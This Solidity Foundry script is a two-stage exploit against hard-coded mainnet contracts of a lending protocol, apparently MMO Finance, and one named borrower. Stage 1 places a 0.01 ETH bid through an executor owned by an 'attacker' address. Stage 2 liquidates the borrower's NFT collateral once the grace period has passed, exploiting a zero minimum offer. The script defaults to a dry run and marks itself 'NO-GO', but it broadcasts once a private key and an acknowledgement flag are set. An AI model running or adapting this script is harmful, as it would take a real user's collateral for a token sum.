// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Ex78Executor} from "./Ex78Executor.sol";

interface Vm78 {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address sender) external;
    function deal(address who, uint256 newBalance) external;
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
}

interface IMToken78 {
    function accrueInterest(uint240 mToken) external returns (uint);
    function borrowBalanceStored(address account, uint240 mToken) external view returns (uint);
    function accrualBlockNumber(uint240 mToken) external view returns (uint256);
    function borrowRatePerBlock(uint240 mToken) external view returns (uint256);
    function auctionGracePeriod() external view returns (uint256);
    function minimumOfferMantissa() external view returns (uint256);
}
interface IMtroller78 {
    function getAccountLiquidity(address account) external view returns (uint, uint, uint);
    function liquidateERC721Allowed(uint240 mToken) external returns (uint);
    function getPrice(uint240 mToken) external view returns (uint);
    function collateralFactorMantissa(uint240 mToken) external view returns (uint);
}
interface IMERC72178 {
    function ownerOf(uint256 tokenId) external view returns (address);
    function lastBlockGracePeriod(uint240 mToken) external view returns (uint);
    function underlyingIDs(uint240 mToken) external view returns (uint256);
}
interface IOldAuction78 {
    function getMaxOffer(uint240 mToken) external view returns (uint256);
    function getMaxOfferor(uint240 mToken) external view returns (address);
    function getCurrentOfferCount(uint240 mToken) external view returns (uint256);
}
interface IERC72178 {
    function ownerOf(uint256 tokenId) external view returns (address);
}
interface IExecutor78 {
    function owner() external view returns (address);
}

/// @title EX-78 MMO Finance guarded Foundry script (stage 1 start / stage 2 liquidate).
/// VERDICT: NO-GO at live state because the Glasses NFT exit market is delisted/unobservable.
/// DRY_RUN=1 (default) simulates stage 1 on a local fork with a test ETH balance; nothing is broadcast.
/// Broadcast requires DRY_RUN=0, PRIVATE_KEY, EX78_STAGE=1|2 and EX78_ACK_NO_GO=1.
contract Ex78Liquidation {
    Vm78 constant vm = Vm78(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant MTROLLER  = 0xB960a46A104bA43d20007a2A63C327F58AFbCa40;
    address constant METHER    = 0xDdf26F3529CA4dC30f484b4F9d3A7ce0b7BD1562;
    address constant MNFT      = 0x628edd22D7064f8983674cc10b667288E4a3C968;
    address constant AUCTION   = 0xEAAd05Ad0D315f4c9D01D523Ded8bc5a84117396;
    address constant GLASSES   = 0xe1A6c315Ea52cC5A80AC312096fEAf490E80a410;
    address constant BORROWER  = 0x8d481496C355f5D4318618A8365aB1D51D440a2C;
    uint240 constant MTOKEN_NFT = 0x2000000000000000003628EDd22D7064F8983674cc10b667288e4a3c968;
    uint240 constant ETH_ID = 0x1000000000000000001ddf26f3529ca4dc30f484b4f9d3a7ce0b7bd1562;

    address constant MTROLLER_IMPL = 0x9a4eedBb5B929DA4f2c4D2a0a624E0F6D3898E47;
    address constant METHER_IMPL   = 0xADED364eC6432B20c46a3C8aaa63f4cb01202e39;
    address constant MNFT_IMPL     = 0x3ca04c78aE5259b1C2D4C189F178Ed2882d73E33;

    bytes32 constant H_MTROLLER = 0x726e258e42bd1c71e31cd392bf433f631706cbab37b50dd24846d8923a5b4ab5;
    bytes32 constant H_METHER   = 0x562d7d5882bacd83a927bf6dd025df9c9e15271f716902c4ed56ce828424b896;
    bytes32 constant H_MNFT     = 0x46ce55959f3f4efafaffa1520db0cf571e3e3bd97bf9b873b6bbe69b1dc9a526;
    bytes32 constant H_AUCTION  = 0x69bd2e36eb56c1c22f1db28fb4a534c1f67430517e8eae886e7ea18f358de424;
    bytes32 constant H_GLASSES  = 0x28cd42e2dc53aee6399e436c925df240998ffa5fd3b011498d8ee7c7a7c3dcba;
    bytes32 constant H_MTROLLER_IMPL = 0x169f94619828180bc1326e4324572fd27145fb8d691ba8a352f986f9f331f253;
    bytes32 constant H_METHER_IMPL   = 0xde961a4187de636ba89528db5e11ba6cc73386d79de2ef5742715c3cc856e33c;
    bytes32 constant H_MNFT_IMPL     = 0x6d9f59279703b6c17deca98e040a3a9375a74b988ad4d081bd2c385f74c3011b;

    event Preflight(
        uint256 stage,
        uint256 blockNumber,
        uint256 debtBefore,
        uint256 liquidityBefore,
        uint256 shortfallBefore,
        uint256 liquidateAllowed,
        uint256 lastBlockGracePeriod,
        uint256 maxOffer,
        address mTokenOwner
    );

    function run() external {
        require(block.chainid == 1, "EX78: chain-id must be 1");
        _checkCode();
        require(IMToken78(METHER).auctionGracePeriod() == 10000, "EX78: grace period changed");
        require(IMToken78(METHER).minimumOfferMantissa() == 0, "EX78: minimum offer no longer 0");
        require(IMERC72178(MNFT).underlyingIDs(MTOKEN_NFT) == 4, "EX78: underlying ID changed");

        uint256 stage = vm.envOr("EX78_STAGE", uint256(1));
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address attacker = pk != 0 ? vm.addr(pk) : vm.envOr("ATTACKER_ADDRESS", address(0xA11CE));

        uint256 debtBefore = IMToken78(METHER).borrowBalanceStored(BORROWER, ETH_ID);
        (uint e0, uint liqBefore, uint shortBefore) = IMtroller78(MTROLLER).getAccountLiquidity(BORROWER);
        uint allowed = IMtroller78(MTROLLER).liquidateERC721Allowed(MTOKEN_NFT);
        uint grace = IMERC72178(MNFT).lastBlockGracePeriod(MTOKEN_NFT);
        uint maxOffer = IOldAuction78(AUCTION).getMaxOffer(MTOKEN_NFT);
        address mOwner = IMERC72178(MNFT).ownerOf(uint256(MTOKEN_NFT));
        emit Preflight(stage, block.number, debtBefore, liqBefore, shortBefore, allowed, grace, maxOffer, mOwner);
        require(e0 == 0, "EX78: liquidity error");

        if (stage == 1) {
            require(mOwner == BORROWER, "EX78: mNFT owner changed");
            require(grace == 0, "EX78: grace already started by another caller");
            require(IOldAuction78(AUCTION).getCurrentOfferCount(MTOKEN_NFT) == 0, "EX78: existing offer");
            require(maxOffer == 0, "EX78: existing max offer");
            if (dryRun) {
                vm.deal(attacker, 1 ether);
                Ex78Executor ex = new Ex78Executor(attacker);
                vm.prank(attacker);
                ex.stage1{value: 0.01 ether}();
            } else {
                require(pk != 0, "EX78: PRIVATE_KEY required");
                require(vm.envOr("EX78_ACK_NO_GO", uint256(0)) == 1, "EX78 NO-GO: set EX78_ACK_NO_GO=1 after reading report");
                vm.startBroadcast(pk);
                Ex78Executor ex = new Ex78Executor(attacker);
                ex.stage1{value: 0.01 ether}();
                vm.stopBroadcast();
            }
        } else if (stage == 2) {
            address executor = vm.envOr("EX78_EXECUTOR", address(0));
            require(executor != address(0), "EX78: EX78_EXECUTOR required for stage 2");
            require(IExecutor78(executor).owner() == attacker, "EX78: executor owner mismatch");
            require(mOwner == BORROWER, "EX78: mNFT owner changed");
            require(grace > 0 && block.number > grace, "EX78: grace period not elapsed");
            require(maxOffer == 0.01 ether, "EX78: bid missing/changed");
            require(IOldAuction78(AUCTION).getMaxOfferor(MTOKEN_NFT) == executor, "EX78: executor not highest bidder");
            require(allowed == 0, "EX78: liquidation not allowed");
            if (dryRun) {
                // Simulate stage 2 only if caller provides a live post-grace fork; otherwise guard above reverts.
                require(pk == 0, "EX78: dry-run stage2 does not need PRIVATE_KEY");
            } else {
                require(pk != 0, "EX78: PRIVATE_KEY required");
                require(vm.envOr("EX78_ACK_NO_GO", uint256(0)) == 1, "EX78 NO-GO: set EX78_ACK_NO_GO=1 after reading report");
                vm.startBroadcast(pk);
                Ex78Executor(payable(executor)).stage2();
                vm.stopBroadcast();
            }
        } else {
            revert("EX78: EX78_STAGE must be 1 or 2");
        }
    }

    function _checkCode() internal view {
        require(keccak256(MTROLLER.code) == H_MTROLLER, "EX78: mtroller codehash changed");
        require(keccak256(METHER.code) == H_METHER, "EX78: mEther codehash changed");
        require(keccak256(MNFT.code) == H_MNFT, "EX78: mNFT codehash changed");
        require(keccak256(AUCTION.code) == H_AUCTION, "EX78: auction codehash changed");
        require(keccak256(GLASSES.code) == H_GLASSES, "EX78: glasses NFT codehash changed");
        require(keccak256(MTROLLER_IMPL.code) == H_MTROLLER_IMPL, "EX78: mtroller impl hash changed");
        require(keccak256(METHER_IMPL.code) == H_METHER_IMPL, "EX78: mEther impl hash changed");
        require(keccak256(MNFT_IMPL.code) == H_MNFT_IMPL, "EX78: mNFT impl hash changed");
    }
}
